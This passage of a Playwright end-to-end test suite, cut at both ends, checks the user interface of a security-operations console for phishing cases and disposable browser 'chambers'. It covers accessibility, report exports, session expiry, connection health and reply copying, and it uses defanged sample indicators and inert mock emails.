      await page.keyboard.press('Shift+Tab');
      expect(await top(), `step ${step}`).toBeGreaterThanOrEqual(-1);
    }

    // Another tab begins at its beginning
    await drawer.evaluate((element) => { element.scrollTop = element.scrollHeight; });
    await drawer.getByTestId('drawer-tab-raw').click();
    const [bar, content] = await drawer.evaluate((element) => ['.drawer-tabs', '.drawer-body'].map((part) => element.querySelector(part)!.getBoundingClientRect()).map((box, i) => i === 0 ? box.bottom : box.top));
    expect(Math.abs(bar - content)).toBeLessThan(2);
    await page.setViewportSize({ width: 1440, height: 900 });

    // Light colours on a dark system: its empty boxes would be dark, as if somebody had ticked them
    // The page follows the system by itself, a moment later. Only then can the test choose other colours.
    const theme = () => page.evaluate(() => document.documentElement.dataset.theme);
    await page.emulateMedia({ colorScheme: 'dark' });
    await expect.poll(theme).toBe('dark');
    const scheme = () => page.evaluate(() => getComputedStyle([...document.querySelectorAll('input')].find((input) => input.checkVisibility()) ?? document.body).colorScheme);
    await page.evaluate(() => { document.documentElement.dataset.theme = 'light'; });
    await expect.poll(scheme).toBe('light');
    await page.evaluate(() => { document.documentElement.dataset.theme = 'dark'; });
    await expect.poll(scheme).toBe('dark');
    await page.emulateMedia({ colorScheme: 'light' });
    await expect.poll(theme).toBe('light');

    // The arrow keys move between the tabs, as in every list of tabs
    await drawer.getByTestId('drawer-tab-raw').focus();
    await page.keyboard.press('ArrowRight');
    await expect(drawer.getByTestId('drawer-tab-overview')).toBeFocused();
    await expect(drawer.getByTestId('drawer-tab-overview')).toHaveAttribute('aria-selected', 'true');

    // The palette opens above the case, says which result is selected, and closes on its own
    await page.keyboard.press('ControlOrMeta+k');
    const input = page.getByTestId('cmd-palette-input');
    await expect(input).toBeFocused();
    await page.keyboard.press('ArrowUp');
    const selected = page.locator(`#${await input.getAttribute('aria-activedescendant')}`);
    await expect(selected).toHaveAttribute('aria-selected', 'true');
    await expect(selected).toBeInViewport();
    await audit('the command palette');
    await page.keyboard.press('Escape');
    await expect(drawer).toBeVisible();
    expect(await focusIsInDrawer()).toBe(true);
    await page.keyboard.press('Escape');
    await expect(drawer).toBeHidden();
    await expect(inspect).toBeFocused();

    // Searching from the palette covers every case, not only the ones in view
    await page.selectOption('#caseStatusFilter', 'Closed');
    await expect(inspect).toHaveCount(0);
    await page.keyboard.press('ControlOrMeta+k');
    await input.fill(`for the keyboard${suffix}`);
    await page.keyboard.press('Enter');
    await expect(inspect).toBeVisible();
    await expect(page.locator('#caseFilter')).toBeFocused();

    // A browser of their own is about to end while they read a case. The warning is behind it, where nothing is read out.
    const launched = await page.evaluate(async () => (await fetch('/api/v1/chambers/launch', {
      method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Requested-With': 'NineLives' },
      body: JSON.stringify({ caseId: 'CASE-ADHOC', targetUrl: null, browserProfile: 'Chromium', ttlMinutes: 15 })
    })).json());
    await page.route('**/api/v1/chambers?limit=*', async (route) => {
      const response = await route.fetch();
      const chambers = await response.json();
      for (const chamber of chambers) if (chamber.chamberId === launched.chamberId) chamber.expiresAtUtc = new Date(Date.now() + 90_000).toISOString();
      await route.fulfill({ response, json: chambers });
    });
    await inspect.click();
    await expect(drawer).toBeVisible();
    await expect(announcer).toContainText(`${launched.chamberId} ends at`, { timeout: 45_000 });
    // Remove the route before burning so teardown cannot race an in-flight route.fetch().
    await page.unroute('**/api/v1/chambers?limit=*');
    await page.keyboard.press('Escape');

    // The name of each button is the same in every row
    await openWorkspace(page, 'chambersCard');
    const burn = page.locator(`[data-chamber="${launched.chamberId}"]`).getByTestId('burn-chamber-btn');
    await expect(burn).toHaveAccessibleDescription(launched.chamberId);
    await burn.click();
    await expect(page.locator('#toastRegion')).toContainText(`${launched.chamberId} is burned.`);
  });

  test('Journey 17 — Checking One Indicator Keeps the Analyst in the Case and the Result With the Case', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'indicator.analyst@contoso.com',
      displayName: 'Indicator Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const title = 'Case with an unchecked link';
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', title);
    await page.fill('#rawInput', 'Reported hxxp://127[.]0[.]0[.]1/admin and CVE-2026-1337');
    await page.uncheck('#runPhishing');
    await page.uncheck('#runCyberbro');
    await page.click('#caseForm button[type="submit"]');
    await openWorkspace(page, 'casesCard');
    await page.getByTestId('cases-body').locator('tr', { hasText: title }).getByTestId('inspect-case-btn').click();
    const drawer = page.locator('#caseDetailDrawer');
    await expect(drawer).toContainText('The link was not opened.');

    // A check updates the view around a form that is being filled in, and does not get in the way of saving it
    await drawer.locator('input[name="assignee"]').fill('night.shift@contoso.com');
    await drawer.getByTestId('ioc-row').getByRole('button', { name: 'Inspect' }).click();
    await expect(drawer.getByTestId('verdict-reasons')).not.toContainText('The link was not opened');
    await expect(drawer.locator('input[name="assignee"]')).toHaveValue('night.shift@contoso.com');
    await page.getByTestId('case-save-btn').dblclick();

    // Nobody with that address has signed in, so it could be a typing error
    await expect(page.getByTestId('unknown-assignee')).toContainText('Nobody called night.shift@contoso.com has signed in');
    await page.getByRole('button', { name: 'Save Anyway' }).click();
    await expect(page.locator('#announcer')).toHaveText('Case updated.');
    await page.getByTestId('drawer-tab-indicators').click();

    const link = drawer.getByTestId('ioc-row').filter({ hasText: 'hxxp://127' });
    const inspect = link.getByRole('button', { name: 'Inspect' });
    await inspect.press('Enter');
    await expect(link).toContainText('Link: ');
    await expect(inspect).toBeFocused();
    await expect(drawer.getByTestId('ioc-row').filter({ hasText: 'CVE-2026-1337' }).getByRole('button')).toHaveText(['Copy']);
    await expect(drawer).toContainText('ask a colleague with the role DetonationOperator');

    // Threat intelligence is turned off in this environment, and the case says so instead of looking clean
    await expect(link.getByRole('button', { name: 'Enrich' })).toHaveCount(0);
    await page.getByTestId('drawer-tab-overview').click();
    await expect(drawer).toContainText('Threat intelligence was not queried.');
    await expect(drawer).not.toContainText('The link was not opened');
    await page.getByTestId('drawer-tab-activity').click();
    await expect(drawer).toContainText('Inspected hxxp://127[.]0[.]0[.]1/admin');
  });

  test('Journey 18 — A List That Could Not Be Refreshed Says So, and Bulk Quarantine Reaches Every Workspace', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'admin.stale@contoso.com',
      displayName: 'Admin With a Bad Connection',
      entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    await expect(page.locator('#auditHealthNote')).toContainText('entries are intact');
    const lists = /\/api\/v1\/(chambers\?|audit\?|cases\/queue)/;
    await page.route(lists, (route) => route.fulfill({ status: 503, contentType: 'application/json', body: '{"message":"Back in a minute"}' }));

    // Old entries stay, but do not pass for the current state
    await openWorkspace(page, 'chambersCard');
    await page.click('#refreshAllBtn');
    await expect(page.locator('#chambersNotice')).toContainText('The chambers could not be refreshed (Back in a minute). What you see is from 20');
    await expect(page.locator('#toastRegion')).toContainText('Some parts could not be refreshed.');
    await openWorkspace(page, 'casesCard');
    await expect(page.locator('#casesNotice')).toContainText('The queue could not be refreshed');

    // Results of an earlier search under a new one would be wrong, and so would a chain that nobody checked
    await openWorkspace(page, 'auditCard');
    await page.fill('#auditFilter', 'chamber.burn');
    await expect(page.locator('#auditNotice')).toContainText('The ledger could not be refreshed');
    await expect(page.locator('#auditHealthNote')).toHaveText('The ledger has not been checked.');
    await expect(page.locator('#chainPill')).toHaveText('Audit ledger: not checked');

    // On a phone, the bar at the top only has room for what is wrong
    await page.setViewportSize({ width: 390, height: 844 });
    await expect(page.locator('#chainPill')).toBeVisible();
    await expect(page.locator('#chamberPill')).toBeHidden();

    await page.unroute(lists);
    await page.fill('#auditFilter', '');
    await expect(page.locator('#auditHealthNote')).toContainText('entries are intact');
    await expect(page.locator('#auditNotice')).toBeHidden();
    await expect(page.locator('#chainPill')).toBeHidden();
    await page.route('**/healthz', (route) => route.fulfill({ status: 503, body: '' }));
    await page.reload();
    await expect(page.locator('#chamberPill')).toHaveText('NineLives does not answer');
    await expect(page.locator('#chamberPill')).toBeVisible();
    await page.unroute('**/healthz');
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.reload();
    await expect(page.locator('#chamberPill')).toContainText('Chambers:');
    await openWorkspace(page, 'chambersCard');
    await page.click('#refreshAllBtn');
    await expect(page.locator('#chambersNotice')).toBeHidden();
    await expect(page.locator('#toastRegion')).toContainText('Everything is up to date.');

    // Someone else launches chambers, of which the page only knows the first
    const launch = async () => {
      const response = await page.request.post('/api/v1/chambers/launch', {
        headers: { 'X-Requested-With': 'NineLives' },
        data: { caseId: 'CASE-ADHOC', targetUrl: 'https://93.184.216.34/stale', browserProfile: 'Firefox', ttlMinutes: 5 }
      });
      expect(response.status()).toBe(201);
      return ((await response.json()) as { chamberId: string }).chamberId;
    };
    const chambers = [await launch()];
    await page.click('#refreshAllBtn');
    await expect(page.locator('#quarantineAllBtn')).toBeEnabled();
    chambers.push(await launch());
    await page.click('#quarantineAllBtn');
    await expect(page.getByTestId('quarantine-form')).toContainText(/^Quarantine \d+ chambers\?/);
    await page.getByTestId('quarantine-reason-input').fill('A browser attacks others');
    await page.getByTestId('quarantine-confirm-btn').click();
    for (const chamber of chambers) {
      const row = page.getByTestId('chambers-body').locator('tr', { hasText: chamber });
      await expect(row).toContainText('Quarantined');
      // They are on hold, so one click is not enough
      await expect(async () => {
        await row.getByTestId('burn-chamber-btn').click();
        await expect(page.getByTestId('burn-confirm-btn')).toBeVisible({ timeout: 500 });
      }).toPass();
      await page.getByTestId('burn-confirm-btn').click();
      await expect(row).toContainText('Burned');
    }
  });

  test('Case drawer traps Shift+Tab focus and mid-decision session expiry returns to the case with saved draft', async ({ page, context }) => {
    await page.setViewportSize({ width: 1024, height: 640 });
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'keyboard-analyst@contoso.com',
      displayName: 'Keyboard Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });

    const created = await page.request.post('/api/v1/cases', {
      headers: { 'X-Requested-With': 'NineLives' },
      data: {
        title: 'Keyboard Expiry Recovery Case',
        rawInput: 'https://keyboard-expiry.invalid/login',
        runPhishingInspection: false,
        runCyberbro: false
      }
    });
    expect(created.status()).toBe(201);
    const { caseId } = (await created.json()) as { caseId: string };

    await page.goto(`/cases/${caseId}`);
    await expect(page.locator('#caseDetailDrawer')).toBeVisible();

    // Shift+Tab from initial drawer focus must wrap inside #caseDetailDrawer rather than escaping to <body>.
    await page.keyboard.press('Shift+Tab');
    const trappedInDrawer = await page.evaluate(() => Boolean(document.activeElement?.closest('#caseDetailDrawer')));
    expect(trappedInDrawer).toBe(true);

    // Start closing decision, then expire the session cookie mid-decision.
    await page.getByTestId('case-close-btn').click();
    await page.locator('#caseDrawerBody select[name="classification"]').selectOption('TruePositive');
    await page.locator('#caseDrawerBody textarea[name="finding"]').fill('Mid-decision draft preserved across expiry.');

    await context.clearCookies();
    await page.getByTestId('case-close-confirm-btn').click();
    await expect(page.locator('#authGate')).toBeVisible();
    await expect(page.locator('#authError')).toContainText('Your unsaved text is kept in this tab');
    await expect(page.locator('#samlLoginBtn')).toHaveAttribute('href', `/saml/login?relayState=${encodeURIComponent(`/cases/${caseId}`)}`);
    const focusedInGate = await page.evaluate(() => Boolean(document.activeElement?.closest('#authGate')));
    expect(focusedInGate).toBe(true);

    // Sign back in in the same tab — drawer reopens automatically on the same case with classification & finding intact.
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'keyboard-analyst@contoso.com',
      displayName: 'Keyboard Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    await expect(page.locator('#caseDetailDrawer')).toBeVisible();
    await expect(page.locator('#caseDrawerTitle')).toContainText('Keyboard Expiry Recovery Case');
    await expect(page.locator('#caseDrawerBody select[name="classification"]')).toHaveValue('TruePositive');
    await expect(page.locator('#caseDrawerBody textarea[name="finding"]')).toHaveValue('Mid-decision draft preserved across expiry.');
  });

  test('Report refresh keeps contrast and never exports a superseded period', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'reports@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });
    await page.goto('/#reportsCard?period=own&from=2026-10-01&to=2026-12-31');
    const card = page.getByTestId('reports-card');
    const csv = page.locator('#reportCsvLink');
    await expect(csv).toHaveAttribute('href', /createdFrom=2026-10-01/);
    let release!: () => void;
    const held = new Promise<void>(resolve => { release = resolve; });
    await page.route('**/api/v1/reports/period?*', async route => {
      await held;
      await route.continue();
    });
    try {
      await page.getByRole('button', { name: 'Refresh', exact: true }).click();
      await expect(card).toHaveAttribute('aria-busy', 'true');
      await expect(card.locator('.report-progress')).toBeVisible();
      await expect(card.locator('section.deck').first()).toHaveCSS('opacity', '1');
      await page.locator('#reportFrom').fill('2026-11-01');
      await expect(csv).toBeHidden();
      await expect(page.locator('#reportFigures')).toBeHidden();
      await expect(page.locator('#reportHandover')).toBeHidden();
      await page.locator('#reportTo').fill('');
      await expect(card).not.toHaveAttribute('aria-busy', 'true');
      await expect(page.locator('#reportNotice')).toContainText('Choose both dates');
      await expect(card.locator('.report-progress')).toBeHidden();
    } finally {
      release();
    }
    await page.unrouteAll({ behavior: 'wait' });
    await expect(csv).toBeHidden();
    await page.locator('#reportTo').fill('2026-11-30');
    await expect(csv).toHaveAttribute('href', /createdFrom=2026-11-01&createdBefore=2026-12-01/);
    await expect(csv).toBeVisible();
  });

  test('Coverage of ranked groups in the console and on paper', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'lead@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });
    const outcomes = { truePositive: 0, falsePositive: 22, benignPositive: 0, undetermined: 0, open: 0 };
    const names = ['Payment advice', 'Shared folder', 'Delivery update', 'Travel expenses', 'Updated terms',
      'Meeting reminder', 'Quarterly briefing', 'New supplier', 'Security training', 'Office move'];
    const groups = names.map(name => ({ name, received: 2, outcomes: { ...outcomes, falsePositive: 2 } }));
    await page.route('**/api/v1/reports/period?*', route => route.fulfill({ json: {
      received: 22, outcomes, days: [{ day: '2026-12-31', received: 22, truePositive: 0 }],
      verdicts: [{ name: 'Suspicious', received: 22, outcomes }],
      sources: [{ name: 'SampleUpload', received: 22, outcomes }], sourcesOmitted: 0,
      rules: groups.map((g, i) => ({ ...g, name: `NL-MAIL-${String(i + 1).padStart(3, '0')}` })),
      rulesOmitted: 3, falseAlarmRulesOmitted: 1, emails: groups, emailsOmitted: 1
    } }));
    await page.goto('/#reportsCard?period=own&from=2026-12-31&to=2026-12-31');
    await expect(page.locator('#reportEmailsHeading')).toContainText('Top 10 (1 omitted)');
    await expect(page.locator('#reportRulesHeading')).toContainText('Top 10 (1 omitted)');
    await expect(page.locator('#reportSourcesHeading')).not.toContainText('omitted');
    await page.emulateMedia({ media: 'print' });
    await expect(page.locator('#reportEmailsHeading')).toBeVisible();
    await expect(page.locator('#reportRulesHeading')).toBeVisible();
  });

  test('Coverage of old successes, failed checks and active sessions', async ({ page }) => {
    // Server clock deliberately differs from the browser. A new ordinary request cannot clear a failed permission check.
    const old = '2027-01-01T01:00:00Z';
    const failed = '2027-01-01T02:00:00Z';
    const recent = '2027-01-01T04:05:00Z';
    let checks = 0;
    const problem = 'Not granted: Ti.ReadWrite.All';
    await page.route('**/api/v1/system', async route => {
      const response = await route.fetch();
      await route.fulfill({ response, json: { ...await response.json(), measuredAtUtc: '2027-01-01T04:10:00Z', connections: [
        { name: 'Microsoft Teams', isEnabled: true, lastSuccessUtc: old, lastFailureUtc: failed },
        { name: 'Microsoft Sentinel', isEnabled: false, lastSuccessUtc: old },
        { name: 'Microsoft Defender', isEnabled: true, lastSuccessUtc: checks ? recent : old,
          lastCheckUtc: checks === 1 ? failed : checks === 2 ? recent : null, checkProblem: checks === 1 ? problem : null },
        { name: 'Cyberbro', isEnabled: true, lastFailureUtc: failed, problem: 'The service refused the request.' }
      ] } });
    });
    await page.route('**/api/v1/system/check', route => {
      checks++;
      return route.fulfill({ json: [{ name: 'Microsoft Defender', problem: checks === 1 ? problem : null }] });
    });
    await page.route('**/healthz', async route => {
      const response = await route.fetch();
      await route.fulfill({ response, json: { ...await response.json(), activeChambers: 201 } });
    });
    let stale = false;
    await page.route('**/api/v1/sessions', route => route.fulfill(stale ? { status: 503, json: { message: 'Try again' } } : { json: [] }));
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'admin@office.example', entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    await openWorkspace(page, 'systemCard');
    await expect(page.locator('#navChambersCount')).toHaveText('201');
    const rows = page.locator('#connectionsBody tr');
    await expect(rows.nth(0)).toContainText('Unknown');
    await expect(rows.nth(0)).toContainText('Last failure');
    await expect(rows.nth(1)).toContainText('Off');
    await expect(rows.nth(2)).toContainText('Unknown');

    // Hold the pre-check snapshot until the failed check has already been rendered.
    let release!: () => void;
    const held = new Promise<void>(resolve => { release = resolve; });
    await page.route('**/api/v1/system', async route => {
      const snapshot = await (await route.fetch()).json();
      await held;
      await route.fulfill({ json: { ...snapshot, measuredAtUtc: '2027-01-01T04:10:00Z', connections: [
        { name: 'Microsoft Defender', isEnabled: true, lastSuccessUtc: recent }
      ] } });
    }, { times: 1 });
    const started = page.waitForRequest('**/api/v1/system');
    await page.click('#refreshAllBtn');
    await started;
    try {
      await page.click('#checkConnectionsBtn');
      await expect(rows.nth(2)).toContainText('Needs action');
    } finally {
      release();
    }
    await expect(page.locator('#toastRegion')).toContainText('Everything is up to date.');
    await expect(rows.filter({ hasText: 'Microsoft Defender' })).toContainText(problem);
    await expect(rows.nth(2)).toContainText('Checked 2027-01-01 02:00');
    await expect(rows.nth(2)).toContainText('2027-01-01 04:05');
    await page.click('#checkConnectionsBtn');
    await expect(rows.nth(2)).toContainText('Last check passed');
    await expect(rows.nth(3)).toContainText('Needs action');
    await openWorkspace(page, 'rbacCard');
    await expect(page.locator('#sessionsBody')).toContainText('No active sessions.');
    stale = true;
    await page.click('#refreshAllBtn');
    await expect(page.locator('#sessionsNotice')).toContainText('What you see is from');
    // Refresh also requests health in parallel. Let its response finish before Playwright disposes the page.
    await page.unrouteAll({ behavior: 'wait' });
  });

  test('Coverage of unknown risk and incomplete Defender searches in the drawer', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'reviewer@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const headers = { 'X-Requested-With': 'NineLives' };
    const response = await page.request.post('/api/v1/artifacts/analyze', {
      headers, data: { fileName: 'coverage.dat', contentBase64: Buffer.alloc(512, 1).toString('base64'),
        runCyberbroHashLookup: false, runPhishingInspection: false }
    });
    expect(response.status()).toBe(200);
    const uploaded = await response.json();
    expect(uploaded).toMatchObject({ verdict: 'Unknown', riskScore: 0, riskScoreAvailable: false, caseRiskScoreAvailable: false });
    const { caseId } = uploaded;
    const url = `/api/v1/cases/${caseId}`;
    const closed = await page.request.patch(url, { headers, data: {
      status: 'Closed', classification: 'Undetermined', comment: 'Unknown file type. Awaiting the original.'
    } });
    expect(closed.ok()).toBe(true);
    expect((await closed.json()).resolution).toMatchObject({ verdict: 'Unknown', riskScore: 0, riskScoreAvailable: false });
    expect((await page.request.patch(url, { headers, data: { status: 'Open' } })).ok()).toBe(true);
    const csv = await (await page.request.get(`/api/v1/cases/export.csv?status=all&q=${caseId}`)).text();
    expect(csv).toContain(',Unknown,,');
    expect(csv.trimEnd()).toMatch(/,no$/);
    const html = await (await page.request.get(`${url}/export/report`)).text();
    expect(html).toContain('Unknown, risk unavailable');
    expect(html).not.toContain('Unknown 0/100');

    await openWorkspace(page, 'auditCard');
    const filtered = page.waitForResponse(response => {
      const url = new URL(response.url());
      return url.pathname === '/api/v1/audit' && url.searchParams.get('q') === 'coverage.dat';
    });
    await page.fill('#auditFilter', 'coverage.dat');
    await filtered;
    const entry = page.getByTestId('audit-body').locator('tr', { hasText: 'sample.analyze' }).first();
    await expect(entry).toBeVisible();
    await entry.click();
    await expect(page.locator('.audit-detail-grid')).toContainText('0 (unavailable)');
    const auditCsv = await (await page.request.get('/api/v1/audit/export.csv?q=coverage.dat')).text();
    expect(auditCsv).toContain('Risk score available');
    expect(auditCsv).toMatch(/sample\.analyze,.*?,no\r?$/m);

    // Only the tenant results are simulated. Keep the actual file, risk and decision history.
    const time = new Date().toISOString();
    await page.route(`**${url}`, async route => {
      const stored = await (await route.fetch()).json();
      await route.fulfill({ json: {
        ...stored,
        exposure: { huntedAtUtc: time, huntedBy: 'lead@office.example', lookbackDays: 30, sightings: [],
          notSearched: [{ defangedValue: 'shared[.]example', reason: 'shared platform' }] },
        emailCopies: { searchedAtUtc: time, searchedBy: 'lead@office.example', lookbackDays: 30, copies: [], termsOmitted: 2 }
      } });
    });
    await page.goto(`/cases/${caseId}`);
    await expect(page.locator('#caseDrawerVerdict .risk-score')).toHaveAttribute('aria-label', 'Risk not known');
    await expect(page.getByTestId('case-earlier-resolution')).toContainText('Unknown, risk unavailable');
    await page.getByTestId('drawer-tab-response').click();
    await expect(page.locator('#exposureSummary')).toContainText('indicators searched in the last 30 days. Indicators not searched: 1.');
    await expect(page.locator('#emailCopiesSummary')).toContainText('terms searched in the last 30 days. Search terms omitted at the limit: 2.');
  });

  test('Quarterly report keeps second precision and all four tables on a short A4 printout', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'board@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });
    const outcomes = { truePositive: 39, falsePositive: 20, benignPositive: 0, undetermined: 0, open: 1 };
    const days = Array.from({ length: 92 }, (_, i) => ({
      day: new Date(Date.UTC(2026, 9, i + 1)).toISOString().slice(0, 10),
      received: i === 91 ? 60 : 0, truePositive: i === 91 ? 39 : 0
    }));
    await page.route('**/api/v1/reports/period?*', route => route.fulfill({ json: {
      received: 60, outcomes, days, hoursToFirstLook: 9 / 3600, hoursToClose: 19 / 3600,
      firstLookCount: 60, firstCloseCount: 59, openWithoutFirstLook: 0, unassignedOpen: 1, repliesDue: 3,
      reopened: 2, changedDecision: 1, rules: [],
      verdicts: [{ name: 'Benign', received: 60, outcomes }],
      sources: [{ name: 'SampleUpload', received: 60, outcomes }],
      emails: [{ name: 'Reported email: Revised salary timetable', received: 40,
        outcomes: { ...outcomes, truePositive: 38, falsePositive: 1 } }]
    } }));
    await page.goto('/#reportsCard?period=own&from=2026-10-01&to=2026-12-31');
    const figures = page.getByTestId('report-figures');
    await expect(figures).toContainText('19 sec');
    await expect(figures).toContainText('59 of 60 timed');
    await expect(page.locator('#reportHandover')).toContainText('Closed reports awaiting a reply: 3');
    await expect(figures).toContainText('9 sec');
    // A4 portrait with the stylesheet's 14 mm margins at 96 CSS pixels per inch.
    await page.setViewportSize({ width: 688, height: 1016 });
    await page.emulateMedia({ media: 'print' });
    await expect(page.locator('#reportTables table:visible')).toHaveCount(4);
    await expect(page.locator('#reportSources')).toContainText('60');
    expect(await page.locator('#reportTables').evaluate(e => e.getBoundingClientRect().bottom + window.scrollY)).toBeLessThanOrEqual(1016);
  });

  async function uploadReports(page: Page, names: string[], subject: string) {
    const headers = { 'X-Requested-With': 'NineLives' };
    const ids: string[] = [];
    for (const name of names) {
      const mail = [
        `From: ${name} <${name}@office.example>`, 'To: reports@office.example',
        'Received: from a by b.eurprd04.prod.outlook.com with HTTPS; Mon, 21 Dec 2026 15:20:15 +0000',
        'X-MS-Exchange-Organization-AuthAs: Internal',
        'Subject: 3|a|b', 'Content-Type: multipart/mixed; boundary="r"', '',
        '--r', 'Content-Type: text/plain', '', '', '--r', 'Content-Type: message/rfc822', '',
        'From: notices@vendor.example', `To: ${name}@office.example`, 'Subject: ' + subject,
        'Content-Type: text/plain', '', 'Please review your payroll details today.', '--r--', ''
      ].join('\r\n');
      const r = await page.request.post('/api/v1/artifacts/analyze?fileName=user-report.eml&runPhishingInspection=false', {
        headers: { ...headers, 'Content-Type': 'message/rfc822' }, data: Buffer.from(mail)
      });
      expect(r.ok()).toBe(true);
      ids.push((await r.json()).caseId);
    }
    return ids;
  }

  test('Shift report opens the exact arrival period for owners and outstanding replies', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'lead@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const [pending, active] = await uploadReports(page, ['jules', 'taylor'], 'Shift report coverage');
    const headers = { 'X-Requested-With': 'NineLives' };
    const close = await page.request.patch(`/api/v1/cases/${pending}`, {
      headers, data: { status: 'Closed', classification: 'FalsePositive', comment: 'Confirmed with sender' }
    });
    expect(close.ok()).toBe(true);
    const now = Date.now();
    const from = new Date(now - 86400000).toISOString().slice(0, 10);
    const to = new Date(now).toISOString().slice(0, 10);
    const before = new Date(now + 86400000).toISOString().slice(0, 10);
    const period = `/#reportsCard?period=own&from=${from}&to=${to}`;
    const getReport = async () => (await page.request.get(`/api/v1/reports/period?from=${from}&before=${before}`)).json();
    const report = await getReport();
    const work = page.locator('#reportHandover');
    await page.goto(period);
    await expect(page.locator('#reportFigures')).toContainText(`${report.firstLookCount} of ${report.received} timed`);
    await expect(work).toContainText(`Active without a recorded first look: ${report.openWithoutFirstLook}`);
    for (const [name, count, id] of [
      ['Active and unassigned', report.unassignedOpen, active],
      ['Closed reports awaiting a reply', report.repliesDue, pending]
    ] as const) {
      expect(count).toBeGreaterThan(0);
      await work.getByRole('button', { name: `${name}: ${count}`, exact: true }).click();
      await expect(page.locator('#caseGroupCampaigns')).not.toBeChecked();
      const link = page.locator('#exportCasesLink');
      await expect(link).toHaveAttribute('href', new RegExp(`createdFrom=${from}.*createdBefore=${before}`));
      const href = (await link.getAttribute('href'))!;
      expect(href).toContain(id === pending ? 'needsFollowUp=reply' : 'assignedTo=none');
      const csv = await (await page.request.get(href)).text();
      expect(csv).toContain(id);
      expect(csv).not.toContain(id === pending ? active : pending);
      const queue = await (await page.request.get(href.replace('export.csv', 'queue'))).json();
      expect(queue.total).toBe(count);
      if (id === pending) {
        await page.reload();
        await expect(link).toHaveAttribute('href', href);
        await expect(page.locator('#caseTimeHeading')).toHaveText('Created (UTC)');
        await page.selectOption('#caseStatusFilter', 'FollowUp/reply');
        await expect(page.locator('#caseTimeHeading')).toHaveText('Closed (UTC)');
        await expect(link).toHaveAttribute('href', new RegExp(`closedFrom=${from}.*closedBefore=${before}`));
      }
      await page.goto(period);
    }
    await expect(work).toContainText(`Closed reports awaiting a reply: ${report.repliesDue}`);
    const refresh = page.getByRole('button', { name: 'Refresh', exact: true });
    for (const isReporterAnswered of [true, false]) {
      const mark = await page.request.patch(`/api/v1/cases/${pending}`, { headers, data: { isReporterAnswered } });
      expect(mark.ok()).toBe(true);
      await refresh.click();
      await expect(work).toContainText(`Closed reports awaiting a reply: ${report.repliesDue - Number(isReporterAnswered)}`);
    }
    expect((await page.request.patch(`/api/v1/cases/${active}`, {
      headers, data: { assignedTo: 'lead@office.example' }
    })).ok()).toBe(true);
    await refresh.click();
    await expect(work).toContainText(`Active and unassigned: ${report.unassignedOpen - 1}`);
  });

  test('Reply and address copies start in the click and wait for verification', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'shift@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const ids = await uploadReports(page, ['ash', 'beau'], 'Overnight payroll ' + crypto.randomUUID());
    const headers = { 'X-Requested-With': 'NineLives' };
    for (const id of ids) {
      expect((await page.request.patch('/api/v1/cases/' + id, {
        headers, data: { status: 'Closed', classification: 'TruePositive', comment: 'Confirmed' }
      })).ok()).toBe(true);
    }
    await page.goto('/cases/' + ids[0]);
    const primary = page.getByTestId('reporter-reply');
    await primary.getByRole('button', { name: 'Draft Reply' }).click();
    const copy = primary.getByRole('button', { name: 'Copy Reply' });
    const addresses = page.getByTestId('copy-campaign-addresses-btn');
    await primary.locator('textarea').fill('Please call the help desk.');
    await page.evaluate(() => {
      // A browser that allows writes only during the original click, before the first await.
      let clicking = false;
      document.addEventListener('click', () => { clicking = true; }, true);
      window.addEventListener('click', () => { clicking = false; });
      Object.defineProperty(navigator, 'clipboard', { value: {
        write: async ([item]: ClipboardItem[]) => {
          if (!clicking) throw new Error('Gesture expired');
          const value = await (await item.getType('text/plain')).text();
          if (document.body.dataset.deny) throw new Error('Denied');
          document.body.dataset.copied = value;
        },
        writeText: async () => { throw new Error('Gesture expired'); }
      } });
    });
    const body = page.locator('body');
    await addresses.click();
    await expect(body).toHaveAttribute('data-copied', 'beau@office.example');
    await copy.click();
    await expect(body).toHaveAttribute('data-copied', 'Please call the help desk.');
    expect((await page.request.patch('/api/v1/cases/' + ids[1], {
      headers, data: { isReporterAnswered: true }
    })).ok()).toBe(true);
    await addresses.click();
    await expect(addresses).toHaveCount(0);
    await expect(body).toHaveAttribute('data-copied', 'Please call the help desk.');
    await primary.locator('textarea').fill('Please call the help desk. Ask for Jo.');
    await body.evaluate(el => { el.dataset.deny = '1'; });
    await copy.click();
    await expect(page.locator('#toastRegion')).toContainText('Unable to copy reply');
    await page.reload();
    await primary.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(primary.locator('textarea')).toHaveValue('Please call the help desk. Ask for Jo.');
  });

  test('Shift handover checks fresh answers before copying and opens the live reply queue', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'next@office.example', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const subject = 'Shift handover ' + crypto.randomUUID();
    const ids = await uploadReports(page, ['eve', 'kai', 'sam'], subject);
    await openWorkspace(page, 'casesCard');
